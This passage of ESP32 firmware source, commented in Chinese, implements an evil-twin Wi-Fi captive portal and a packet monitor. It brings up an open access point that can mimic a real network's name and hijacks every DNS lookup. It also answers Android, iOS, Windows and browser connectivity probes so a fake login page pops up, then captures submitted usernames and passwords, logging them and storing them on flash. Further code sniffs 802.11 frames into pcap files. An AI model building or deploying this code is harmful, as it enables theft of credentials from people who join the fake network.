    "box-shadow:0 4px 16px rgba(0,0,0,.15);max-width:360px;width:100%}"
    ".ico{width:56px;height:56px;border-radius:50%;margin:0 auto 14px;"
    "background:linear-gradient(145deg,#2f6fd0,#1d4f9c);display:flex;"
    "align-items:center;justify-content:center;font-size:28px;color:#fff}"
    "h1{margin:0 0 8px;font-size:19px}p{margin:0;font-size:13px;color:#7b879d}"
    "</style></head><body><div class=box><div class=ico>&#10003;</div>"
    "<h1>认证成功</h1><p>正在为你跳转，请稍候…</p></div></body></html>";

/* application/x-www-form-urlencoded -> 明文。%XX 解成字节，'+' 解成空格。 */
static void portal_url_decode(const char *src, char *dst, size_t dst_len)
{
    size_t o = 0;
    while (*src && o + 1 < dst_len) {
        if (*src == '%' && src[1] && src[2]) {
            char h[3] = { src[1], src[2], '\0' };
            dst[o++] = (char)strtol(h, NULL, 16);
            src += 3;
        } else if (*src == '+') {
            dst[o++] = ' ';
            src++;
        } else {
            dst[o++] = *src++;
        }
    }
    dst[o] = '\0';
}

/* 定长拷贝：截断补齐 '\0'，避免 snprintf 的 format-truncation 告警 */
static void portal_copy_str(char *dst, size_t dst_sz, const char *src)
{
    if (dst == NULL || dst_sz == 0) return;
    size_t n = strlen(src);
    if (n >= dst_sz) n = dst_sz - 1;
    memcpy(dst, src, n);
    dst[n] = '\0';
}

/* 从 application/x-www-form-urlencoded 的原始 body 里取某个键的值，
 * 顺手做 %XX / '+' 解码。找到返回长度，没找到返回 -1。
 * 注意传进来的 body 是**未解码**的原文。 */
static int portal_form_get(const char *body, const char *key, char *out, size_t out_sz)
{
    size_t klen = strlen(key);
    const char *p = body;

    while (p != NULL && *p != '\0') {
        const char *eq = strchr(p, '=');
        if (eq == NULL) break;

        const char *amp = strchr(eq + 1, '&');
        size_t vlen = amp ? (size_t)(amp - (eq + 1)) : strlen(eq + 1);

        if ((size_t)(eq - p) == klen && memcmp(p, key, klen) == 0) {
            char raw[PORTAL_FIELD_MAX * 3 + 1];
            size_t cp = vlen < sizeof(raw) - 1 ? vlen : sizeof(raw) - 1;
            memcpy(raw, eq + 1, cp);
            raw[cp] = '\0';

            char dec[PORTAL_FIELD_MAX * 3 + 1];
            portal_url_decode(raw, dec, sizeof(dec));

            portal_copy_str(out, out_sz, dec);
            return (int)strlen(out);
        }
        p = amp ? amp + 1 : NULL;
    }
    return -1;
}

/* 门户提掉落盘。SPIFFS 一共 4MB，无上限追加会把整个分区写满，
 * 满了之后 pcap、握手导出这些功能全部哑火。这里封顶 64KB。 */
#define PORTAL_LOG_MAX (64 * 1024)

static void portal_log(const char *text)
{
    /* 注意：这里跑在 httpd 任务里（默认 4096 字节栈），不要放大数组。
     * 第一次挂载若要格式化 4MB 分区会卡几十秒，绝不能在这个任务里做。 */
    if (!div_store_mounted()) {
        div_store_init_async();
        return;
    }

    const char *path = DIV_STORE_ROOT "/captures/portal.txt";
    size_t len = strlen(text);

    /* 首次写入时问一次现有大小，之后自己累加，不反复 stat */
    static size_t s_size;
    static bool s_size_known;
    if (!s_size_known) {
        struct stat st;
        s_size = (stat(path, &st) == 0 && st.st_size > 0) ? (size_t)st.st_size : 0;
        s_size_known = true;
    }

    if (s_size + len + 1 > PORTAL_LOG_MAX) {
        ESP_LOGW(TAG, "portal.txt capped at %u B, submission dropped",
                 (unsigned)PORTAL_LOG_MAX);
        return;
    }

    if (div_store_write(path, text, len, true) &&
        div_store_write(path, "\n", 1, true)) {
        s_size += len + 1;
    }
}

static esp_err_t portal_post(httpd_req_t *req)
{
    S.portal_hits++;

    /* 首页表单发的是 user=...&pass=... ，长度不会过百。
     * 仍然按 content_len 全读，循环收，避免被截断成半截表单。
     * 缓冲区故意压在 384 字节：这个函数跑在 httpd 任务上（默认栈 4096）。 */
    char body[384];
    size_t want = req->content_len;
    if (want > sizeof(body) - 1) want = sizeof(body) - 1;

    size_t got = 0;
    int retry = 0;
    while (got < want) {
        int r = httpd_req_recv(req, body + got, want - got);
        if (r == HTTPD_SOCK_ERR_TIMEOUT && ++retry < 3) continue;
        if (r <= 0) break;
        got += (size_t)r;
    }
    body[got] = '\0';

    if (got > 0) {
        /* 只保留原始 urlencoded body，从它里面抠字段；
         * portal_form_get 内部自己做 %XX / '+' 解码，不要先解再解一次。 */
        portal_hit_t h;
        memset(&h, 0, sizeof(h));

        if (portal_form_get(body, "user", h.user, sizeof(h.user)) < 0) {
            h.user[0] = '\0';
        }
        if (portal_form_get(body, "pass", h.pass, sizeof(h.pass)) < 0) {
            h.pass[0] = '\0';
        }

        if (h.user[0] == '\0' && h.pass[0] == '\0') {
            /* 不是标准表单（比如有人手搓 POST）：整串解码后原样留一份 */
            portal_url_decode(body, body, sizeof(body));
            portal_copy_str(h.user, sizeof(h.user), body);
        }

        uint32_t seq = S.portal_submits;
        S.hit[seq % PORTAL_HITS_MAX] = h;
        S.portal_submits = seq + 1;

        ESP_LOGW(TAG, "captured #%lu  user='%s' pass='%s'",
                 (unsigned long)(seq + 1), h.user, h.pass);

        char line[112];
        int n = snprintf(line, sizeof(line), "user=%s pass=%s", h.user, h.pass);
        if (n > 0) {
            if (n >= (int)sizeof(line)) n = (int)sizeof(line) - 1;
            portal_log(line);
        }
    }

    httpd_resp_set_type(req, "text/html; charset=utf-8");
    httpd_resp_set_hdr(req, "Cache-Control", "no-store, no-cache, must-revalidate");
    return httpd_resp_send(req, PORTAL_OK_HTML, HTTPD_RESP_USE_STRLEN);
}

/* 浏览器会顺手要 favicon。走通配符会回一整页 HTML + 200，
 * 部分安卓 CNA 会因此重试弹窗。这里直接给个 204 空响应。 */
static esp_err_t portal_no_content(httpd_req_t *req)
{
    httpd_resp_set_status(req, "204 No Content");
    httpd_resp_set_hdr(req, "Cache-Control", "max-age=86400");
    return httpd_resp_send(req, NULL, 0);
}

/* 有人直接 GET /go 的时候别给 405，回首页重来一遍。 */
static esp_err_t portal_go_redirect(httpd_req_t *req)
{
    httpd_resp_set_status(req, "302 Found");
    httpd_resp_set_hdr(req, "Location", "http://192.168.4.1/");
    httpd_resp_set_hdr(req, "Cache-Control", "no-store");
    return httpd_resp_send(req, NULL, 0);
}

static void dns_task(void *arg)
{
    (void)arg;
    int sock = socket(AF_INET, SOCK_DGRAM, IPPROTO_UDP);
    if (sock < 0) {
        ESP_LOGE(TAG, "dns socket failed");
        S.dns_task = NULL;
        vTaskDelete(NULL);
        return;
    }

    struct sockaddr_in addr = {0};
    addr.sin_family = AF_INET;
    addr.sin_addr.s_addr = htonl(INADDR_ANY);
    addr.sin_port = htons(53);
    if (bind(sock, (struct sockaddr *)&addr, sizeof(addr)) < 0) {
        ESP_LOGE(TAG, "dns bind failed");
        close(sock);
        S.dns_task = NULL;
        vTaskDelete(NULL);
        return;
    }

    static const uint8_t answer[] = {
        0xc0, 0x0c,             /* pointer to question name */
        0x00, 0x01,             /* type A */
        0x00, 0x01,             /* class IN */
        0x00, 0x00, 0x00, 0x3c, /* ttl 60 */
        0x00, 0x04,             /* rdlength */
        192, 168, 4, 1,         /* 192.168.4.1 */
    };

    /* recvfrom 默认永久阻塞：S.portal_run 置 false 之后任务还是卡在调用里，
     * div_portal_stop() 等不到它退出，下次 START 又会新开一个，socket 一路漏。
     * 加个接收超时，让它每 300ms 自己醒过来看一眼退出标志。 */
    struct timeval tv = { .tv_sec = 0, .tv_usec = 300000 };
    setsockopt(sock, SOL_SOCKET, SO_RCVTIMEO, &tv, sizeof(tv));

    uint8_t buf[512];
    while (S.portal_run) {
        struct sockaddr_in from;
        socklen_t fl = sizeof(from);
        int n = recvfrom(sock, buf, sizeof(buf), 0, (struct sockaddr *)&from, &fl);
        if (n < 12) continue;

        buf[2] |= 0x80;   /* QR = response */
        buf[3] &= 0xF0;   /* RA=0, rcode=0 */
        buf[6] = 0x00;
        buf[7] = 0x01;    /* ANCOUNT = 1 */
        buf[8] = 0x00; buf[9] = 0x00;
        buf[10] = 0x00; buf[11] = 0x00;

        if (n + (int)sizeof(answer) < (int)sizeof(buf)) {
            memcpy(buf + n, answer, sizeof(answer));
            sendto(sock, buf, n + sizeof(answer), 0, (struct sockaddr *)&from, fl);
        }
    }
    close(sock);
    S.dns_task = NULL;
    vTaskDelete(NULL);
}

/* 把 AP 接口从各种残留状态里拽回来。
 *
 * 板子开机时 net_link 已经把驱动拉起来并设成 WIFI_MODE_STA，ESP-NOW 在跑。
 * div_atk_init 走的是"射频已起"那条分支，只补了一次 set_mode(APSTA) —— 这
 * 就留下三个坑，任何一个都能让 192.168.4.1 打不开：
 *   1. 模式被 net_link 顶回 STA，AP 接口根本没起来
 *   2. AP netif 的 IP 不是 192.168.4.1（或压根没拿到）
 *   3. DHCP server 没起，手机拿不到地址，自然也访问不到网关
 * 这里全部按幂等方式重设一遍，再把实际生效的值打出来。 */
static bool portal_ap_bringup(const char *name)
{
    esp_netif_t *ap = esp_netif_get_handle_from_ifkey("WIFI_AP_DEF");
    if (ap == NULL) {
        ap = esp_netif_create_default_wifi_ap();
        if (ap == NULL) {
            ESP_LOGE(TAG, "ap netif create failed");
            return false;
        }
        ESP_LOGW(TAG, "ap netif created late");
    }

    esp_err_t err = esp_wifi_set_mode(WIFI_MODE_APSTA);
    if (err != ESP_OK) {
        ESP_LOGE(TAG, "set_mode APSTA: %s", esp_err_to_name(err));
    }

    wifi_config_t apc = {0};
    size_t nl = strlen(name);
    if (nl > sizeof(apc.ap.ssid)) nl = sizeof(apc.ap.ssid);
    memcpy(apc.ap.ssid, name, nl);
    apc.ap.ssid_len = (uint8_t)nl;
    apc.ap.channel = 6;
    apc.ap.max_connection = 4;
    apc.ap.authmode = WIFI_AUTH_OPEN;
    err = esp_wifi_set_config(WIFI_IF_AP, &apc);
    if (err != ESP_OK) {
        ESP_LOGE(TAG, "ap set_config: %s", esp_err_to_name(err));
        return false;
    }

    err = esp_wifi_start();
    if (err != ESP_OK && err != ESP_ERR_WIFI_STATE) {
        ESP_LOGW(TAG, "wifi_start: %s", esp_err_to_name(err));
    }

    /* 门户首页、DNS 劫持、302 跳转全都写死指着 192.168.4.1，这里必须坐实 */
    esp_netif_ip_info_t want = {0};
    IP4_ADDR(&want.ip, 192, 168, 4, 1);
    IP4_ADDR(&want.gw, 192, 168, 4, 1);
    IP4_ADDR(&want.netmask, 255, 255, 255, 0);

    esp_netif_ip_info_t have = {0};
    esp_netif_get_ip_info(ap, &have);
    if (have.ip.addr != want.ip.addr) {
        esp_netif_dhcps_stop(ap);
        esp_netif_set_ip_info(ap, &want);
    }
    esp_netif_dhcps_start(ap);   /* 已经起过会返回错误，忽略即可 */

    /* DHCP option 114：把门户地址直接塞进 DHCP 应答。
     * iOS 14+ / Android 11+ 认这个选项，一拿到租约就弹登录窗，
     * 不必等它自己去探测 —— 这是"连上就弹"最稳的一条路。
     * 注意：库只保存指针，这串必须是常驻的，所以用 static。 */
    static const char s_captive_uri[] = "http://192.168.4.1/";
    esp_err_t oerr = esp_netif_dhcps_option(ap, ESP_NETIF_OP_SET,
                                            ESP_NETIF_CAPTIVEPORTAL_URI,
                                            (void *)s_captive_uri,
                                            sizeof(s_captive_uri) - 1);
    if (oerr != ESP_OK) {
        ESP_LOGW(TAG, "dhcp opt114: %s", esp_err_to_name(oerr));
    }

    esp_netif_get_ip_info(ap, &have);
    ESP_LOGW(TAG, "AP '%s' ip=" IPSTR " gw=" IPSTR " mask=" IPSTR,
             name, IP2STR(&have.ip), IP2STR(&have.gw), IP2STR(&have.netmask));
    return true;
}

bool div_portal_start(const char *ssid)
{
    if (!div_wifi_init()) return false;
    div_atk_stop_all();

    const char *name = (ssid && ssid[0]) ? ssid : div_portal_ssid();
    if (!portal_ap_bringup(name)) return false;

    S.portal_hits = 0;
    S.portal_run = true;

    httpd_config_t cfg = HTTPD_DEFAULT_CONFIG();
    cfg.server_port = 80;
    cfg.lru_purge_enable = true;
    cfg.max_uri_handlers = 24;      /* 默认 8 个，这里注册了 20 条 */
    cfg.stack_size = 8192;          /* 默认 4096，表单解析+落盘会吃掉一大半 */
    httpd_handle_t srv = NULL;
    esp_err_t herr = httpd_start(&srv, &cfg);
    if (herr != ESP_OK) {
        ESP_LOGE(TAG, "httpd start failed: %s (port 80 already in use?)",
                 esp_err_to_name(herr));
        S.portal_run = false;
        return false;
    }
    S.http = srv;

    /* 探测端点必须注册在通配符之前，否则会被通配处理函数吃掉 */
    httpd_uri_t probe_android = {.uri = "/generate_204",       .method = HTTP_GET, .handler = portal_probe};
    httpd_uri_t probe_gen_204 = {.uri = "/gen_204",            .method = HTTP_GET, .handler = portal_probe};
    httpd_uri_t probe_ios     = {.uri = "/hotspot-detect.html",.method = HTTP_GET, .handler = portal_probe};
    httpd_uri_t probe_ios2    = {.uri = "/library/test/success.html", .method = HTTP_GET, .handler = portal_probe};
    httpd_uri_t probe_win     = {.uri = "/ncsi.txt",           .method = HTTP_GET, .handler = portal_probe};
    httpd_uri_t probe_win2    = {.uri = "/connecttest.txt",    .method = HTTP_GET, .handler = portal_probe};
    httpd_uri_t probe_captive = {.uri = "/redirect",           .method = HTTP_GET, .handler = portal_probe};
    /* 下面这几条是各家浏览器/系统自己的探测路径，命中就弹窗。
     * 少一条，那类设备就只是"连上了但没网"，不会主动弹。 */
    httpd_uri_t probe_ff      = {.uri = "/success.txt",        .method = HTTP_GET, .handler = portal_probe};
    httpd_uri_t probe_ff2     = {.uri = "/canonical.html",     .method = HTTP_GET, .handler = portal_probe};
    httpd_uri_t probe_chrome  = {.uri = "/204",                .method = HTTP_GET, .handler = portal_probe};
    httpd_uri_t probe_kindle  = {.uri = "/kindle-wifi/wifistub.html", .method = HTTP_GET, .handler = portal_probe};

    httpd_uri_t get_root = {.uri = "/", .method = HTTP_GET, .handler = portal_get};
    httpd_uri_t get_any  = {.uri = "/*", .method = HTTP_GET, .handler = portal_get};
    httpd_uri_t post_go  = {.uri = "/go", .method = HTTP_POST, .handler = portal_post};
    httpd_uri_t get_go   = {.uri = "/go", .method = HTTP_GET, .handler = portal_go_redirect};
    httpd_uri_t get_icon = {.uri = "/favicon.ico", .method = HTTP_GET, .handler = portal_no_content};

    httpd_register_uri_handler(srv, &probe_android);
    httpd_register_uri_handler(srv, &probe_gen_204);
    httpd_register_uri_handler(srv, &probe_ios);
    httpd_register_uri_handler(srv, &probe_ios2);
    httpd_register_uri_handler(srv, &probe_win);
    httpd_register_uri_handler(srv, &probe_win2);
    httpd_register_uri_handler(srv, &probe_captive);
    httpd_register_uri_handler(srv, &probe_ff);
    httpd_register_uri_handler(srv, &probe_ff2);
    httpd_register_uri_handler(srv, &probe_chrome);
    httpd_register_uri_handler(srv, &probe_kindle);
    httpd_register_uri_handler(srv, &get_icon);
    httpd_register_uri_handler(srv, &get_go);
    httpd_register_uri_handler(srv, &post_go);
    httpd_register_uri_handler(srv, &get_root);
    httpd_register_uri_handler(srv, &get_any);

    xTaskCreate(dns_task, "portal_dns", 4096, NULL, 4, &S.dns_task);

    /* 打一遍真正生效的配置，排查时一眼就能看出是哪个环节没落地 */
    wifi_config_t rbk = {0};
    if (esp_wifi_get_config(WIFI_IF_AP, &rbk) == ESP_OK) {
        ESP_LOGW(TAG, "portal up: ssid='%s' ch%u auth=%d",
                 (char *)rbk.ap.ssid, (unsigned)rbk.ap.channel, (int)rbk.ap.authmode);
    } else {
        ESP_LOGW(TAG, "portal up: %s (config readback failed)", name);
    }
    return true;
}

void div_portal_stop(void)
{
    if (!S.portal_run) return;
    S.portal_run = false;

    if (S.http) {
        httpd_stop((httpd_handle_t)S.http);
        S.http = NULL;
    }

    /* DNS 任务靠 SO_RCVTIMEO 自己转出来，等它把 socket 关掉再走。
     * 真等不到就直接删掉，别留个孤儿任务继续占着 53 端口。 */
    for (int i = 0; i < 50 && S.dns_task != NULL; i++) {
        vTaskDelay(pdMS_TO_TICKS(20));
    }
    if (S.dns_task != NULL) {
        ESP_LOGW(TAG, "dns task stuck in recvfrom, deleting");
        vTaskDelete(S.dns_task);
        S.dns_task = NULL;
    }

    div_atk_stop_all();

    /* 把 AP 接口收掉，无线还给 ESP-NOW。
     * 原来这里一条都不做：点了 STOP 之后 NJUPT-cmcc 其实还在广播，
     * 模式也停在 APSTA，对讲那边等于被晾着。 */
    esp_err_t err = esp_wifi_set_mode(WIFI_MODE_STA);
    if (err != ESP_OK) {
        ESP_LOGW(TAG, "back to STA: %s", esp_err_to_name(err));
    }
    esp_wifi_set_channel(6, WIFI_SECOND_CHAN_NONE);   /* 与 net_link 的 ESPNOW_CHANNEL 一致 */
    ESP_LOGW(TAG, "portal down, radio back to STA");
}

bool div_portal_running(void) { return S.portal_run; }

int div_portal_clients(void)
{
    wifi_sta_list_t list = {0};
    if (esp_wifi_ap_get_sta_list(&list) != ESP_OK) return 0;
    return list.num;
}

uint32_t div_portal_hits(void) { return S.portal_hits; }

uint32_t div_portal_submits(void) { return S.portal_submits; }

int div_portal_recent(div_portal_hit_t *out, int max)
{
    if (out == NULL || max <= 0) return 0;

    int total = (int)S.portal_submits;
    int n = total < PORTAL_HITS_MAX ? total : PORTAL_HITS_MAX;
    if (n > max) n = max;

    for (int i = 0; i < n; i++) {
        /* 最新的一笔在 (total-1)，往回走 */
        int slot = (total - 1 - i) % PORTAL_HITS_MAX;
        portal_copy_str(out[i].user, sizeof(out[i].user), S.hit[slot].user);
        portal_copy_str(out[i].pass, sizeof(out[i].pass), S.hit[slot].pass);
    }
    return n;
}

/* ───────────────────────── packet monitor ───────────────────────── */

bool div_mon_start(void)
{
    if (!div_wifi_init()) return false;
    div_atk_stop_all();

    S.mgmt = S.ctrl = S.data = 0;
    S.beacon = S.probe_req = S.deauth = S.assoc = 0;
    S.pcap_n = 0;
    S.pcap_total = 0;
    S.mon_ch = 1;
    S.mon_last_hop = 0;
    S.mon_run = true;

    promiscuous_set(true);
    esp_wifi_set_channel(S.mon_ch, WIFI_SECOND_CHAN_NONE);
    return true;
}

void div_mon_stop(void)
{
    if (!S.mon_run) return;
    S.mon_run = false;
    promiscuous_set(false);
}

void div_mon_get(div_mon_stats_t *out)
{
    if (out == NULL) return;
    out->mgmt = S.mgmt;
    out->ctrl = S.ctrl;
    out->data = S.data;
    out->beacon = S.beacon;
    out->probe_req = S.probe_req;
    out->deauth = S.deauth;
    out->assoc = S.assoc;
    out->channel = S.mon_ch;
    out->running = S.mon_run;
    out->captured = S.pcap_total;
}

/** Hop for the UI when the monitor page is visible.
 *
 *  注意这是由界面刷新驱动的，而界面大约 1 秒刷一次 ——
 *  所以实际跳频速率是 1Hz，不是参数里写的毫秒数。 */
void div_mon_tick(void)
{
    if (!S.mon_run) return;
    hop_channel(300);
}

/* PCAP global header + per-frame record */
static void put_le32(uint8_t *p, uint32_t v)
{
    p[0] = (uint8_t)v; p[1] = (uint8_t)(v >> 8);
    p[2] = (uint8_t)(v >> 16); p[3] = (uint8_t)(v >> 24);
}

/* 24 字节 radiotap 头：只带信道和 dBm 信号强度。
 *
 * 原来用的是 DLT_IEEE802_11（105），裸 802.11 帧本身不带任何射频信息，
 * 而设备在 1~13 之间跳频 —— 导出的 pcap 里每一帧都不知道来自哪个信道，
 * RSSI 也丢了，等于最难做的判断（信号从哪来）完全做不了。
 * 改成 DLT_IEEE802_11_RADIO（127）+ radiotap，Wireshark 会显示频道和信号。 */
static void build_radiotap(uint8_t *rt, uint8_t ch, int8_t rssi)
{
    memset(rt, 0, 24);

    rt[0] = 0x00;                       /* it_version */
    rt[1] = 0x00;                       /* pad */
    rt[2] = 24; rt[3] = 0x00;           /* it_len = 24 */
    /* it_present: bit3 = CHANNEL, bit5 = DBM_ANTSIGNAL */
    put_le32(rt + 4, (1u << 3) | (1u << 5));

    uint16_t freq = (uint16_t)(2412 + ((int)ch - 1) * 5);
    rt[8] = (uint8_t)(freq & 0xff);
    rt[9] = (uint8_t)(freq >> 8);
    rt[10] = 0xC0; rt[11] = 0x00;       /* flags: 2GHz | OFDM */
    rt[12] = (uint8_t)rssi;             /* dBm，有符号 */
}

bool div_mon_save_pcap(char *path, size_t path_len)
{
    if (!div_store_init()) return false;
    if (S.pcap_buf == NULL) return false;

    static int seq;
    snprintf(path, path_len, DIV_STORE_ROOT "/captures/pcap_%04d.pcap", ++seq);

    uint8_t gh[24];
    put_le32(gh + 0, 0xa1b2c3d4);
    gh[4] = 2; gh[5] = 0; gh[6] = 4; gh[7] = 0;
    put_le32(gh + 8, 0);
    put_le32(gh + 12, 0);
    put_le32(gh + 16, 65535);
    put_le32(gh + 20, 127);           /* DLT_IEEE802_11_RADIO（带 radiotap） */

    if (!div_store_write(path, gh, sizeof(gh), false)) return false;

    uint8_t rec[16];
    uint8_t rt[24];
    int n = S.pcap_n;
    int start = (S.pcap_total > (uint32_t)PCAP_FRAMES) ? S.pcap_n : 0;
    int count = (S.pcap_total < (uint32_t)PCAP_FRAMES) ? n : PCAP_FRAMES;

    /* 一次性打开再批量写：原来每帧调用两次 div_store_write，
     * 192 帧就是 384 次 fopen/fclose，光文件系统开销就够卡几秒。 */
    void *fh = div_store_open(path, "ab");
    if (fh == NULL) {
        ESP_LOGW(TAG, "pcap reopen failed");
        return false;
    }

    /* 时间戳以环形缓冲里最早那一帧为基准，保证单调递增且带真实间隔。
     * 原来是直接写 0，导出的包在 Wireshark 里全挤在 1970-01-01。 */
    uint32_t base_us = (count > 0) ? S.pcap_ts[start] : 0;

    bool ok = true;
    for (int i = 0; i < count && ok; i++) {
        int slot = (start + i) % PCAP_FRAMES;
        uint16_t len = S.pcap_len[slot];
        if (len == 0) continue;

        uint32_t d = S.pcap_ts[slot] - base_us;
        put_le32(rec + 0, d / 1000000u);            /* ts_sec */
        put_le32(rec + 4, d % 1000000u);            /* ts_usec */
        put_le32(rec + 8, (uint32_t)len + 24);
        put_le32(rec + 12, (uint32_t)len + 24);

        build_radiotap(rt, S.pcap_ch[slot], (int8_t)S.pcap_rssi[slot]);
        ok = div_store_put(fh, rec, sizeof(rec)) &&
             div_store_put(fh, rt, sizeof(rt)) &&
             div_store_put(fh, S.pcap_buf + (size_t)slot * PCAP_SNAPLEN, len);
    }
    div_store_close(fh);
    if (!ok) return false;

    ESP_LOGI(TAG, "pcap saved: %d frames", count);
    return true;
}
